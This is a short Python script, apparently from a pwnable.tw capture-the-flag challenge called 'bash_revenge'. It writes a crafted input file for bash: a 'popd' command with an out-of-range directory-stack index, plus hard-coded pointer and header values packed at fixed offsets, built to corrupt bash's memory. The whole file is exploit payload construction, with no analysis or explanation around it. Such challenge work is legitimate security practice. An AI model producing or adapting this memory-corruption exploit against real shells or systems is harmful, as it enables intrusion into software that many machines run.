import struct

LOCALBUF = 0x6b7c40
H_OFF = 0x40
B = LOCALBUF + H_OFF + 8
P_OFF = 0x38
M = (LOCALBUF + P_OFF)//8

b = bytearray(b' ' * 128)
s = ('popd +-%d;A=1;echo M1 >&2 #' % M).encode()
b[0:len(s)] = s
b[P_OFF:P_OFF+8] = struct.pack('<Q', B)
b[H_OFF:H_OFF+8] = struct.pack('<Q', 0x30555503f7)
b[0x78:0x7c] = struct.pack('<I', 0x30)
b[0x7f] = 0x0a
open('/home/folly/ctf/pwnable.tw/bash_revenge/work/input.bin', 'wb').write(bytes(b))
print('written', len(bytes(b)))
